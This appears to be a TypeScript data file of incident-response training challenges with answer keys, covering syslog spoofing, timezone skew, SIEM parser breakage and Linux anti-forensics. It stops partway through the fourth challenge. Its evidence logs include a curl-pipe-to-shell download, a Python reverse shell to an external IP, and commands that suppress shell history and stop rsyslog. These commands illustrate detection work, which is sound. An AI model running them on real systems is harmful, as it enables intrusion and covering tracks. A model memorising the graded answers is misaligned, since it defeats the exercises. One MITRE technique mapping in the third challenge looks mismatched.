import type { AcademyServerChallengeDefinition } from '../types';

export const SYSLOG_SIEM_IR_CHALLENGES: readonly AcademyServerChallengeDefinition[] = [
  {
    "challengeId": "ir-01",
    "incidentId": "INC-ACA-IR-01",
    "topicSlug": "syslog-siem-ir",
    "orderInTopic": 1,
    "title": "Unauthenticated Legacy Syslog Injection Spoofing Firewall Telemetry",
    "difficulty": "Easy",
    "severity": "High",
    "environment": "Enterprise Rsyslog Collector & SIEM Pipeline",
    "estimatedMinutes": 10,
    "tags": [
      "syslog",
      "log-spoofing",
      "rsyslog",
      "tls-6514"
    ],
    "learningObjectives": [
      "Spot forged unauthenticated plaintext syslog packets by comparing network transport metadata against claimed log source",
      "Identify insecure rsyslog `imudp` listeners accepting arbitrary subnet traffic",
      "Migrate syslog forwarding to mutually authenticated TLS over TCP/6514 (`imtcp` + `gtls`)"
    ],
    "briefing": "SOC analysts noticed suspicious firewall \"PERMIT\" syslog messages claiming `fw-edge-01` (`10.80.0.1`) allowed traffic, yet `fw-edge-01` local logs have no matching entries. Packet captures at `siem-ingest-01` (`10.80.1.50`) reveal plaintext syslog spoofing.",
    "objective": "Inspect the rsyslog configuration and packet metadata to locate the spoofing workstation and secure the syslog transport.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "siem-ingest-01 /etc/rsyslog.conf",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "siem-ingest-01",
        "content": "module(load=\"imudp\")\ninput(type=\"imudp\" port=\"514\")\n# TLS imtcp on port 6514 NOT configured; no firewall source restriction on UDP/514"
      },
      {
        "id": "ev-2",
        "label": "tcpdump UDP/514 Capture on siem-ingest-01",
        "category": "Packet Capture",
        "formatHint": "text",
        "sourceDevice": "siem-ingest-01",
        "content": "11:02:14.221 IP 10.80.0.1.514 > 10.80.1.50.514: SYSLOG <134>Dec 10 11:02:14 fw-edge-01 %ASA-6-302013: Built outbound TCP connection\n11:02:18.904 IP 10.80.44.9.55120 > 10.80.1.50.514: SYSLOG <134>Dec 10 11:02:18 fw-edge-01 %ASA-6-302013: Built fake management permit for 10.80.44.9"
      }
    ],
    "topology": null,
    "hints": [
      "Compare the IP-layer source address of the second packet in ev-2 (`sport 55120`) against the claimed hostname inside the syslog payload body (`fw-edge-01`).",
      "Because `imudp` on `udp/514` lacks cryptographic identity or source-IP filtering, any workstation can inject arbitrary log lines into the SIEM.",
      "Disable `imudp` (`udp/514`), migrate to RFC 5425 Syslog-over-TLS (`tcp/6514`) with client certificate mTLS verification, and restrict SIEM ingest ACLs strictly to approved forwarders."
    ],
    "investigationFields": [
      {
        "id": "spoofing_host_ip",
        "label": "True Source IP Injecting Forged Firewall Syslog Entries",
        "prompt": "Select the workstation IPv4 address logged in tcpdump sending fake `fw-edge-01` logs.",
        "type": "single_select",
        "weight": 35,
        "required": true,
        "options": [
          {
            "id": "ip-10-80-44-9",
            "label": "10.80.44.9"
          },
          {
            "id": "ip-10-80-0-1",
            "label": "10.80.0.1"
          },
          {
            "id": "ip-10-80-1-50",
            "label": "10.80.1.50"
          },
          {
            "id": "ip-10-80-44-1",
            "label": "10.80.44.1"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "insecure_transport",
        "label": "Unauthenticated Syslog Protocol/Port Allowing Spoofing",
        "prompt": "Select the unauthenticated syslog protocol and port currently configured in `/etc/rsyslog.conf`.",
        "type": "single_select",
        "weight": 30,
        "required": true,
        "options": [
          {
            "id": "proto-udp-514",
            "label": "udp/514"
          },
          {
            "id": "proto-tcp-6514",
            "label": "tcp/6514"
          },
          {
            "id": "proto-tcp-514",
            "label": "tcp/514"
          },
          {
            "id": "proto-udp-162",
            "label": "udp/162"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "syslog_hardening",
        "label": "Required Syslog Integrity & Transport Controls",
        "prompt": "Select all required syslog integrity and transport controls.",
        "type": "multi_select",
        "weight": 35,
        "required": true,
        "options": [
          {
            "id": "enable_tls_6514",
            "label": "Migrate plaintext syslog ingestion to Syslog-over-TLS (`tcp/6514`, RFC 5425) with mutual client certificate authentication"
          },
          {
            "id": "restrict_ingest_acl",
            "label": "Disable `imudp` on user-reachable networks and restrict SIEM ingest to authorized forwarder IPs"
          },
          {
            "id": "enable_udp_broadcast",
            "label": "Switch rsyslog to UDP broadcast `255.255.255.255:514`"
          },
          {
            "id": "trust_payload_hostname",
            "label": "Keep legacy syslog open to all workstations and filter only by the syslog payload header string"
          }
        ],
        "expectedSelectionCount": 2
      }
    ],
    "gradingRules": [
      {
        "fieldId": "spoofing_host_ip",
        "canonicalAnswer": "ip-10-80-44-9",
        "optionExplanations": {
          "ip-10-80-44-9": "The UDP/514 `tcpdump` capture shows user workstation `10.80.44.9` injecting forged syslog messages claiming hostname `fw-edge-01`.",
          "ip-10-80-0-1": "`10.80.0.1` is the legitimate `fw-edge-01` firewall IP.",
          "ip-10-80-1-50": "`10.80.1.50` is `siem-ingest-01` itself (the destination collector).",
          "ip-10-80-44-1": "`10.80.44.1` did not transmit the spoofed syslog datagrams."
        },
        "missedGuidance": "Review ev-2 carefully to extract the exact IP address or CIDR prefix involved."
      },
      {
        "fieldId": "insecure_transport",
        "canonicalAnswer": "proto-udp-514",
        "optionExplanations": {
          "proto-udp-514": "`/etc/rsyslog.conf` loads `imudp` on `udp/514`, which provides zero sender authentication or transport encryption.",
          "proto-tcp-6514": "`tcp/6514` is Syslog-over-TLS (RFC 5425), which is commented out / not yet enabled.",
          "proto-tcp-514": "Plaintext `tcp/514` is not the UDP socket captured in `tcpdump`.",
          "proto-udp-162": "`udp/162` is SNMP Traps, not syslog ingestion."
        },
        "missedGuidance": "Check `imudp port=\"514\"` in ev-1."
      },
      {
        "fieldId": "syslog_hardening",
        "canonicalAnswer": [
          "enable_tls_6514",
          "restrict_ingest_acl"
        ],
        "optionExplanations": {
          "enable_tls_6514": "RFC 5425 TLS on `tcp/6514` with mutual client certificates cryptographically authenticates log senders and protects telemetry in transit.",
          "restrict_ingest_acl": "Disabling open `imudp` and ACL-restricting ingest to authorized forwarders blocks workstation spoofing at the network layer.",
          "enable_udp_broadcast": "UDP broadcast exposes sensitive logs to the entire LAN and worsens spoofing risk.",
          "trust_payload_hostname": "Attackers trivially forge the plaintext `fw-edge-01` string inside UDP syslog headers."
        },
        "missedGuidance": "Use Syslog-over-TLS (`tcp/6514`) with mTLS authentication and block unauthorized UDP/514 sources."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "spoofing_host_ip": "ip-10-80-44-9",
        "insecure_transport": "proto-udp-514",
        "syslog_hardening": [
          "enable_tls_6514",
          "restrict_ingest_acl"
        ]
      },
      "incidentSummary": "Workstation `10.80.44.9` exploited unauthenticated `imudp` (`udp/514`) on `siem-ingest-01` to inject forged `%ASA-6-302013` syslog records impersonating `fw-edge-01`.",
      "rootCause": "Plaintext UDP/514 syslog has no sender authentication or transport encryption and was left reachable from user subnets.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "EV-1",
          "finding": "input(type=\"imudp\" port=\"514\")",
          "supportsConclusion": "Accepts unauthenticated UDP syslog datagrams."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "EV-2",
          "finding": "IP 10.80.44.9.55120 > 10.80.1.50.514 ... fw-edge-01",
          "supportsConclusion": "Proves payload hostname spoofing from 10.80.44.9."
        }
      ],
      "stepByStepWalkthrough": [
        "Compare network source IP (`10.80.44.9`) in ev-2 against the syslog message header (`fw-edge-01`).",
        "Verify `/etc/rsyslog.conf` runs `imudp` without TLS or ingress ACLs."
      ],
      "containmentSteps": [
        "Block `10.80.44.9` from SIEM ingest and quarantine the host for investigation."
      ],
      "remediationSteps": [
        "Configure RFC 5425 Syslog-over-TLS (`tcp/6514`) with client cert auth (`x509/name`), disable `imudp`, and lock down SIEM ingest via management VLAN ACLs."
      ],
      "verificationSteps": [
        "Confirm `ss -ulnp` no longer binds UDP/514 and test that unauthorized TCP/6514 connections fail TLS mTLS handshake."
      ],
      "keyTakeaways": [
        "Legacy UDP/514 syslog offers zero authenticity and allows trivial log injection/poisoning.",
        "Always authenticate log forwarders via TLS (TCP/6514) and isolate SIEM ingest interfaces."
      ],
      "mitreTechniques": [
        "T1070 - Indicator Removal",
        "T1565 - Data Manipulation"
      ],
      "references": [
        {
          "title": "RFC 5425 - Transport Layer Security (TLS) Transport Mapping for Syslog",
          "identifier": "RFC 5425"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ir-02",
    "incidentId": "INC-ACA-IR-02",
    "topicSlug": "syslog-siem-ir",
    "orderInTopic": 2,
    "title": "Multi-Timezone Log Skew Masking True Sequence of Initial Compromise",
    "difficulty": "Easy",
    "severity": "Medium",
    "environment": "Distributed Web, Auth & Switch Logs",
    "estimatedMinutes": 10,
    "tags": [
      "timeline-analysis",
      "utc",
      "timezone-skew",
      "ir"
    ],
    "learningObjectives": [
      "Normalize multi-timezone timestamps (`-0500`, `+0100`, `UTC`) accurately to UTC before building an IR timeline",
      "Avoid false cause-and-effect assumptions caused by unaligned local system clocks",
      "Enforce UTC + NTP across all enterprise logging sources"
    ],
    "briefing": "Junior analysts concluded that a local cron script ran *before* any external HTTP request because the Apache log reads `09:15:10` while `auth.log` reads `14:14:55`. Normalize every artifact to UTC to reconstruct the real sequence.",
    "objective": "Convert all event timestamps to UTC, determine which event actually happened first, and identify the external initial-access IP.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "Web Proxy Access Log (Timezone: America/New_York EST -0500)",
        "category": "Web Logs",
        "formatHint": "text",
        "sourceDevice": "web-01",
        "content": "198.51.100.75 - - [10/Dec/2026:09:14:30 -0500] \"POST /cgi-bin/upload.cgi HTTP/1.1\" 200 1842\n198.51.100.75 - - [10/Dec/2026:09:15:10 -0500] \"GET /health HTTP/1.1\" 200 128"
      },
      {
        "id": "ev-2",
        "label": "Linux Host auth.log & auditd (Timezone: UTC +0000)",
        "category": "Host Logs",
        "formatHint": "text",
        "sourceDevice": "web-01",
        "content": "2026-12-10T14:14:42Z web-01 auditd: EXECVE uid=33(www-data) cmd=\"/bin/sh -c curl http://198.51.100.75/s.sh | sh\"\n2026-12-10T14:14:55Z web-01 sshd[812]: Accepted publickey for deploy from 10.20.1.40"
      }
    ],
    "topology": null,
    "hints": [
      "A `-0500` offset is 5 hours behind UTC, so add 5 hours to the Apache access log timestamps in ev-1 before comparing them against the `+0000` UTC timestamps in ev-2.",
      "Compare normalized UTC timestamps: (1) `14:14:30Z` POST `/cgi-bin/upload.cgi` from `198.51.100.75`; (2) `14:14:42Z` `www-data` spawned `/bin/sh` (`auditd`); (3) `14:14:55Z` normal admin SSH.",
      "Standardize all host and network clocks on NTP + UTC (`timedatectl set-timezone UTC`) and store ISO-8601 offsets in SIEM ingestion."
    ],
    "investigationFields": [
      {
        "id": "utc_initial_access",
        "label": "Normalized UTC Timestamp of Initial POST /cgi-bin/upload.cgi",
        "prompt": "Select the normalized UTC timestamp corresponding to `10/Dec/2026:09:14:30 -0500` (initial `POST /cgi-bin/upload.cgi`).",
        "type": "single_select",
        "weight": 35,
        "required": true,
        "options": [
          {
            "id": "ts-14-14-30z",
            "label": "14:14:30Z"
          },
          {
            "id": "ts-04-14-30z",
            "label": "04:14:30Z"
          },
          {
            "id": "ts-09-14-30z",
            "label": "09:14:30Z"
          },
          {
            "id": "ts-14-14-55z",
            "label": "14:14:55Z"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "initial_src_ip",
        "label": "External IP Responsible for Initial Exploitation",
        "prompt": "Identify the external source IP responsible for the earliest confirmed initial access event.",
        "type": "single_select",
        "weight": 30,
        "required": true,
        "options": [
          {
            "id": "ip-198-51-100-75",
            "label": "198.51.100.75"
          },
          {
            "id": "ip-10-20-1-40",
            "label": "10.20.1.40"
          },
          {
            "id": "ip-203-0-113-82",
            "label": "203.0.113.82"
          },
          {
            "id": "ip-198-51-100-145",
            "label": "198.51.100.145"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "timeline_fixes",
        "label": "Chronological Conclusion & Logging Best Practices",
        "prompt": "Select all accurate chronological conclusions and logging best practices.",
        "type": "multi_select",
        "weight": 35,
        "required": true,
        "options": [
          {
            "id": "web_exploit_first",
            "label": "The HTTP upload preceded the `www-data` shell execution (`14:14:42Z`) by 12 seconds once normalized to UTC"
          },
          {
            "id": "standardize_utc_ntp",
            "label": "Configure all servers and network appliances to log in UTC (`+0000`) synchronized via authenticated NTP"
          },
          {
            "id": "ssh_caused_shell",
            "label": "The `deploy` SSH login at `14:14:55Z` occurred before the HTTP upload"
          },
          {
            "id": "strip_offsets",
            "label": "Remove timezone offsets from Apache logs to simplify parsing"
          }
        ],
        "expectedSelectionCount": 2
      }
    ],
    "gradingRules": [
      {
        "fieldId": "utc_initial_access",
        "canonicalAnswer": "ts-14-14-30z",
        "optionExplanations": {
          "ts-14-14-30z": "EST (`-0500`) is 5 hours behind UTC, so adding 5 hours to `09:14:30 -0500` yields `14:14:30Z`, proving the HTTP upload preceded the `14:14:42Z` shell.",
          "ts-04-14-30z": "Subtracting 5 hours instead of adding 5 hours applies the timezone offset backward.",
          "ts-09-14-30z": "Treating `09:14:30` as already UTC ignores the `-0500` offset and skews the timeline by 5 hours.",
          "ts-14-14-55z": "`14:14:55Z` is the later `deploy` SSH event in `auth.log`, not the initial HTTP upload."
        },
        "missedGuidance": "Re-examine the evidence artifacts to identify the exact technical indicator, setting, or value documented in the telemetry."
      },
      {
        "fieldId": "initial_src_ip",
        "canonicalAnswer": "ip-198-51-100-75",
        "optionExplanations": {
          "ip-198-51-100-75": "Once timestamps are normalized to UTC, external IP `198.51.100.75` sent the `POST /cgi-bin/upload.cgi` exploit at `14:14:30Z`, 12 seconds before `www-data` shell execution.",
          "ip-10-20-1-40": "`10.20.1.40` is the internal host/admin IP for the later `14:14:55Z` `deploy` SSH login, not the initial external exploiter.",
          "ip-203-0-113-82": "`203.0.113.82` does not appear in the web proxy or Linux host logs.",
          "ip-198-51-100-145": "`198.51.100.145` does not appear in these logs."
        },
        "missedGuidance": "Check the client IP on the `09:14:30 -0500` POST line in ev-1."
      },
      {
        "fieldId": "timeline_fixes",
        "canonicalAnswer": [
          "web_exploit_first",
          "standardize_utc_ntp"
        ],
        "optionExplanations": {
          "web_exploit_first": "Normalizing `09:14:30 -0500` to `14:14:30Z` establishes the exact causal sequence: upload (`14:14:30Z`) -> `www-data` shell (`14:14:42Z`).",
          "standardize_utc_ntp": "Standardizing every log source to UTC with authenticated NTP prevents multi-timezone forensic errors.",
          "ssh_caused_shell": "`14:14:55Z` occurred 25 seconds AFTER the `14:14:30Z` upload, not before.",
          "strip_offsets": "Stripping timezone offsets destroys the metadata required to reconstruct accurate UTC timelines."
        },
        "missedGuidance": "In UTC, `14:14:30Z` (POST) happened before `14:14:42Z` (shell), and all logging infra should standardize on UTC + NTP."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "utc_initial_access": "ts-14-14-30z",
        "initial_src_ip": "ip-198-51-100-75",
        "timeline_fixes": [
          "web_exploit_first",
          "standardize_utc_ntp"
        ]
      },
      "incidentSummary": "Unaligned timezones (`-0500` EST on Apache vs `UTC` on `auditd`) misled triage. Normalizing `09:14:30 -0500` to `14:14:30Z` proves `198.51.100.75` exploited `/cgi-bin/upload.cgi` 12 seconds before `www-data` executed the reverse shell at `14:14:42Z`.",
      "rootCause": "Web server logged local `-0500` timestamps while host security logs used UTC, distorting naive chronological sorting.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "EV-1",
          "finding": "198.51.100.75 ... [10/Dec/2026:09:14:30 -0500] POST /cgi-bin/upload.cgi",
          "supportsConclusion": "Converts to 14:14:30Z (earliest event)."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "EV-2",
          "finding": "2026-12-10T14:14:42Z auditd: EXECVE uid=33(www-data)",
          "supportsConclusion": "Occurs 12 seconds after POST upload."
        }
      ],
      "stepByStepWalkthrough": [
        "Add +05:00 to `09:14:30 -0500` yielding `14:14:30Z`.",
        "Order events in UTC: `14:14:30Z` upload -> `14:14:42Z` `www-data` shell -> `14:14:55Z` admin login."
      ],
      "containmentSteps": [
        "Block `198.51.100.75`, isolate `web-01`, and remove `/cgi-bin/upload.cgi` / dropped `s.sh` artifacts."
      ],
      "remediationSteps": [
        "Standardize all enterprise logging systems to UTC synchronized via NTP and preserve explicit ISO-8601 timezone offsets in SIEM parsers."
      ],
      "verificationSteps": [
        "Confirm `timedatectl` shows `Time zone: Etc/UTC` across servers and SIEM normalizes offsets on ingest."
      ],
      "keyTakeaways": [
        "Never build an incident timeline from raw log timestamps without verifying timezone offsets and NTP drift."
      ],
      "mitreTechniques": [
        "T1190 - Exploit Public-Facing Application",
        "T1059.004 - Unix Shell"
      ],
      "references": [
        {
          "title": "NIST SP 800-92 - Guide to Computer Security Log Management",
          "identifier": "NIST SP 800-92"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ir-03",
    "incidentId": "INC-ACA-IR-03",
    "topicSlug": "syslog-siem-ir",
    "orderInTopic": 3,
    "title": "Broken SIEM Parser Schema Causing Silent Detection Blindness After Firmware Upgrade",
    "difficulty": "Easy",
    "severity": "High",
    "environment": "SIEM Ingest Pipeline & Edge VPN Concentrator",
    "estimatedMinutes": 10,
    "tags": [
      "siem-parser",
      "detection-engineering",
      "blind-spot",
      "vpn"
    ],
    "learningObjectives": [
      "Diagnose SIEM detection outages caused by vendor log schema changes after upgrades",
      "Correlate raw syslog payloads against parser extraction regexes and dead-letter queues",
      "Monitor parser drop/unparsed metrics as critical SIEM health alerts"
    ],
    "briefing": "Detection rule `VPN-BruteForce-High` has fired ZERO alerts for 48 hours right after `vpn-gw-01` upgraded firmware. Yet users report lockouts and raw `rsyslog` archives show thousands of failed logins from an external/untrusted host.",
    "objective": "Compare the new raw syslog line against the SIEM parser definition and ingest metrics to identify why alerts broke.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "vpn-gw-01 Raw Syslog vs SIEM Parser Pattern",
        "category": "SIEM Config",
        "formatHint": "text",
        "sourceDevice": "siem-parser-01",
        "content": "# Raw syslog emitted AFTER firmware upgrade:\n2026-12-10T06:11:04Z vpn-gw-01 AUTH_FAIL user=\"jdoe\" source-ip=203.0.113.82 reason=\"bad_password\"\n\n# SIEM Parser Regex (vpn_auth_v1):\npattern = AUTH_FAIL user=\"(?P<user>[^\"]+)\" src_ip=(?P<src_ip>\\S+) reason=\"(?P<reason>[^\"]+)\"\n# Rule VPN-BruteForce-High triggers on: event.category == \"vpn_auth_fail\" AND count(src_ip) >= 20 in 5m"
      },
      {
        "id": "ev-2",
        "label": "SIEM Ingest Queue Metrics",
        "category": "SIEM Telemetry",
        "formatHint": "json",
        "sourceDevice": "siem-parser-01",
        "content": "{\n  \"pipeline\": \"vpn_auth_v1\",\n  \"events_received_1h\": 4920,\n  \"parsed_ok_1h\": 0,\n  \"unparsed_dlq_1h\": 4920,\n  \"last_successful_match\": \"2026-12-08T09:00:00Z (exact time of vpn-gw-01 upgrade)\"\n}"
      }
    ],
    "topology": null,
    "hints": [
      "Compare the exact key-value field names emitted in the post-upgrade raw syslog line in ev-1 against the regex capture group expected by `vpn_auth_v1`.",
      "Because `source-ip=` didn’t match `src_ip=`, 100% of `4920` events failed parsing (`unparsed_dlq_1h: 4920`), starving `VPN-BruteForce-High`.",
      "Update the parser to accept `(?:src_ip|source-ip)=`, reprocess the dead-letter backlog, and add SIEM alerting on `unparsed_dlq` spikes or sudden parsed-event drops."
    ],
    "investigationFields": [
      {
        "id": "changed_field_token",
        "label": "New Key Name Emitted by vpn-gw-01 That Broke the Parser",
        "prompt": "Which key name in the post-upgrade raw log replaced `src_ip=` and broke the SIEM parser?",
        "type": "single_select",
        "weight": 35,
        "required": true,
        "options": [
          {
            "id": "key-source-ip",
            "label": "source-ip"
          },
          {
            "id": "key-client-addr",
            "label": "client_addr"
          },
          {
            "id": "key-remote-host",
            "label": "remote_host"
          },
          {
            "id": "key-src-addr",
            "label": "src_addr"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "attacking_ip",
        "label": "Brute-Force Source IP Buried in Unparsed Queue",
        "prompt": "Select the external IPv4 address logged in the raw `AUTH_FAIL` event.",
        "type": "single_select",
        "weight": 30,
        "required": true,
        "options": [
          {
            "id": "ip-203-0-113-82",
            "label": "203.0.113.82"
          },
          {
            "id": "ip-198-51-100-75",
            "label": "198.51.100.75"
          },
          {
            "id": "ip-10-80-44-9",
            "label": "10.80.44.9"
          },
          {
            "id": "ip-198-51-100-180",
            "label": "198.51.100.180"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "detection_eng_fixes",
        "label": "Detection Engineering Fixes Required",
        "prompt": "Select all required detection engineering fixes.",
        "type": "multi_select",
        "weight": 35,
        "required": true,
        "options": [
          {
            "id": "update_regex_and_replay",
            "label": "Update `vpn_auth_v1` parser to match both the legacy and post-upgrade IP field names and replay the 48h unparsed backlog"
          },
          {
            "id": "alert_on_dlq",
            "label": "Monitor parser drop/DLQ rates and include SIEM pipeline validation in appliance upgrade change checklists"
          },
          {
            "id": "lower_threshold_1",
            "label": "Lower `VPN-BruteForce-High` threshold to 1 without fixing `vpn_auth_v1`"
          },
          {
            "id": "drop_unparsed_silently",
            "label": "Discard `unparsed_dlq` logs automatically so storage stays low"
          }
        ],
        "expectedSelectionCount": 2
      }
    ],
    "gradingRules": [
      {
        "fieldId": "changed_field_token",
        "canonicalAnswer": "key-source-ip",
        "optionExplanations": {
          "key-source-ip": "After the firmware upgrade, `vpn-gw-01` changed `src_ip=` to `source-ip=`, causing `vpn_auth_v1` regex extraction to fail and dump events into `unparsed_dlq`.",
          "key-client-addr": "`client_addr` does not appear in the raw `vpn-gw-01` syslog format.",
          "key-remote-host": "`remote_host` is not the schema key introduced by the upgrade.",
          "key-src-addr": "`src_addr` is not the field token emitted in the post-upgrade log."
        },
        "missedGuidance": "Review ev-1 to identify the exact technical indicator, setting, or value documented in the telemetry."
      },
      {
        "fieldId": "attacking_ip",
        "canonicalAnswer": "ip-203-0-113-82",
        "optionExplanations": {
          "ip-203-0-113-82": "The raw `vpn-gw-01` `AUTH_FAIL` syslog record explicitly contains `source-ip=203.0.113.82`, hidden inside the unparsed queue.",
          "ip-198-51-100-75": "`198.51.100.75` does not appear in `vpn-gw-01` logs.",
          "ip-10-80-44-9": "`10.80.44.9` is an internal IP not present in `vpn-gw-01` events.",
          "ip-198-51-100-180": "`198.51.100.180` is not the brute-forcing IP in this unparsed log."
        },
        "missedGuidance": "Check the IP on the `AUTH_FAIL` line in ev-1."
      },
      {
        "fieldId": "detection_eng_fixes",
        "canonicalAnswer": [
          "update_regex_and_replay",
          "alert_on_dlq"
        ],
        "optionExplanations": {
          "update_regex_and_replay": "Supporting both `src_ip=` and `source-ip=` restores live detection, and replaying the 48h DLQ reveals any missed compromises.",
          "alert_on_dlq": "Alerting on parser drop/DLQ spikes and gating upgrades on SIEM schema tests prevents silent detection blindness.",
          "lower_threshold_1": "Lowering alert thresholds accomplishes nothing while the parser extracts zero events.",
          "drop_unparsed_silently": "Discarding unparsed logs destroys forensic evidence whenever upstream log formats change."
        },
        "missedGuidance": "Fix the parser regex + replay the unparsed logs, and add DLQ monitoring + post-upgrade SIEM checks."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "changed_field_token": "key-source-ip",
        "attacking_ip": "ip-203-0-113-82",
        "detection_eng_fixes": [
          "update_regex_and_replay",
          "alert_on_dlq"
        ]
      },
      "incidentSummary": "A firmware upgrade on `vpn-gw-01` changed `src_ip=` to `source-ip=`, causing `vpn_auth_v1` to route all 4,920/hr `AUTH_FAIL` events to `unparsed_dlq` and blinding `VPN-BruteForce-High` to attacks from `203.0.113.82`.",
      "rootCause": "Brittle parser regex (`src_ip=`) combined with lack of parser failure alerting and post-upgrade SIEM verification.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "EV-1",
          "finding": "source-ip=203.0.113.82 vs parser src_ip=",
          "supportsConclusion": "Exact field name mismatch."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "EV-2",
          "finding": "parsed_ok_1h: 0, unparsed_dlq_1h: 4920",
          "supportsConclusion": "Proves 100% parse failure since upgrade."
        }
      ],
      "stepByStepWalkthrough": [
        "Notice `parsed_ok_1h: 0` starting at the exact upgrade timestamp in ev-2.",
        "Diff the raw log (`source-ip=`) against `vpn_auth_v1` (`src_ip=`)."
      ],
      "containmentSteps": [
        "Block `203.0.113.82` and patch `vpn_auth_v1` immediately, then re-ingest the 48-hour DLQ to detect any compromised accounts."
      ],
      "remediationSteps": [
        "Alert whenever `unparsed_dlq` spikes or `parsed_ok` drops to zero, and require SIEM telemetry verification before closing device upgrade tickets."
      ],
      "verificationSteps": [
        "Confirm `parsed_ok_1h` matches `events_received_1h` and `VPN-BruteForce-High` fires cleanly in test simulation."
      ],
      "keyTakeaways": [
        "Silent SIEM parser breakage turns high-confidence detections into total blind spots.",
        "Monitor SIEM pipeline health (`parsed_ok` vs `unparsed_dlq`) as Tier-1 operational telemetry."
      ],
      "mitreTechniques": [
        "T1110.003 - Password Spraying",
        "T1562.002 - Impair Defenses: Disable Windows Event Logging"
      ],
      "references": [
        {
          "title": "MITRE ATT&CK Detection Engineering & Pipeline Health",
          "identifier": "MITRE D3FEND"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ir-04",
    "incidentId": "INC-ACA-IR-04",
    "topicSlug": "syslog-siem-ir",
    "orderInTopic": 4,
    "title": "Detecting Evasive Linux Shell Activity Despite HISTFILE Suppression & Tampered Rsyslog",
    "difficulty": "Medium",
    "severity": "Critical",
    "environment": "Linux ERP Server with Kernel Auditd & EDR",
    "estimatedMinutes": 15,
    "tags": [
      "auditd",
      "anti-forensics",
      "defense-evasion",
      "execve"
    ],
    "learningObjectives": [
      "Detect anti-forensics techniques (`unset HISTFILE`, `rsyslog` service tampering) on Linux hosts",
      "Pivot to kernel-level `auditd` `SYSCALL`/`EXECVE` records when shell history and user-space syslog are suppressed",
      "Reconstruct decoded payload execution and C2 destination from audit logs"
    ],
    "briefing": "IR responders checking `app-erp-02` (`10.30.18.14`) found `/root/.bash_history` truncated to 0 bytes and `rsyslog` stopped since 04:10Z. Fortunately, kernel `auditd` immutable rules remained running and captured process telemetry.",
    "objective": "Correlate `auditd` logs, `systemctl` telemetry, and network connections to reconstruct what commands ran and how persistence/evasion was attempted.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "app-erp-02 Bash History & Rsyslog Status",
        "category": "Host Telemetry",
        "formatHint": "text",
        "sourceDevice": "app-erp-02",
        "content": "$ ls -la /root/.bash_history\n-rw------- 1 root root 0 Dec 10 04:10 /root/.bash_history\n$ systemctl status rsyslog\nActive: inactive (dead) since Thu 2026-12-10 04:10:08Z (stopped by pid 4102)"
      },
      {
        "id": "ev-2",
        "label": "/var/log/audit/audit.log (Captured by immutable -e 2 kernel rules)",
        "category": "Audit Logs",
        "formatHint": "text",
        "sourceDevice": "app-erp-02",
        "content": "type=EXECVE msg=audit(1796875806.101:412): argc=3 a0=\"export\" a1=\"HISTFILE=/dev/null\" a2=\"HISTSIZE=0\"\ntype=EXECVE msg=audit(1796875808.220:413): argc=3 a0=\"systemctl\" a1=\"stop\" a2=\"rsyslog\"\ntype=EXECVE msg=audit(1796875815.504:418): argc=3 a0=\"python3\" a1=\"-c\" a2=\"import socket,os,pty;s=socket.socket();s.connect(('198.51.100.145',4443));os.dup2(s.fileno(),0);pty.spawn('/bin/bash')\"\ntype=SYSCALL msg=audit(1796875815.504:418): arch=c000003e syscall=59 success=yes uid=0 euid=0 tty=pts0 comm=\"python3\" exe=\"/usr/bin/python3.11\""
      },
      {
        "id": "ev-3",
        "label": "Perimeter Firewall Outbound Connection Log",
        "category": "Firewall Logs",
        "formatHint": "json",
        "sourceDevice": "fw-core-01",
        "content": "{\n  \"ts\": \"2026-12-10T04:10:15Z\",\n  \"src_ip\": \"10.30.18.14\",\n  \"dst_ip\": \"198.51.100.145\",\n  \"dst_port\": 4443,\n  \"proto\": \"TCP\",\n  \"action\": \"ALLOWED\"\n}"
      }
    ],
    "topology": {
      "summary": "Linux ERP server forwards local logs to SIEM collector while maintaining outbound network connectivity through perimeter firewall.",
      "nodes": [
        {
          "id": "erp",
          "label": "app-erp-02",
          "type": "server",
          "role": "server",
          "zone": "internal",
          "ipOrCidr": "10.30.18.14"
        },
        {
          "id": "fw",
          "label": "fw-core-01",
          "type": "firewall",
          "role": "firewall",
          "zone": "edge",
          "ipOrCidr": "10.30.0.1"
        },
        {
          "id": "c2",
          "label": "External Endpoint",
          "type": "endpoint",
          "role": "external",
          "zone": "external",
          "ipOrCidr": "198.51.100.145"
        }
      ],
      "links": [
        {
          "from": "erp",
          "to": "fw",
          "label": "python3 reverse shell"
        },
        {
          "from": "fw",
          "to": "c2",
          "label": "TCP/4443"
        }
      ]
    },
    "hints": [
      "`.bash_history` is purely user-space and trivial to defeat (`HISTFILE=/dev/null`), whereas `auditd` with `-e 2` captures `EXECVE` syscalls directly inside the Linux kernel.",
      "Look at `audit.log` (ev-2): PID stopped `rsyslog` at `04:10:08Z`, then launched a `python3` reverse shell connecting to `198.51.100.145` on `tcp/4443` under `uid=0` (`root`).",
      "Alert in SIEM immediately on `systemctl stop rsyslog` or `auditd` heartbeat loss, stream `auditd` off-box via immutable kernel rules (`-e 2`), and restrict outbound server egress."
    ],
    "investigationFields": [
      {
        "id": "c2_ip",
        "label": "External C2 IP Contacted by the Python Reverse Shell",
        "prompt": "Select the external C2 IPv4 address from `audit.log` and `fw-core-01`.",
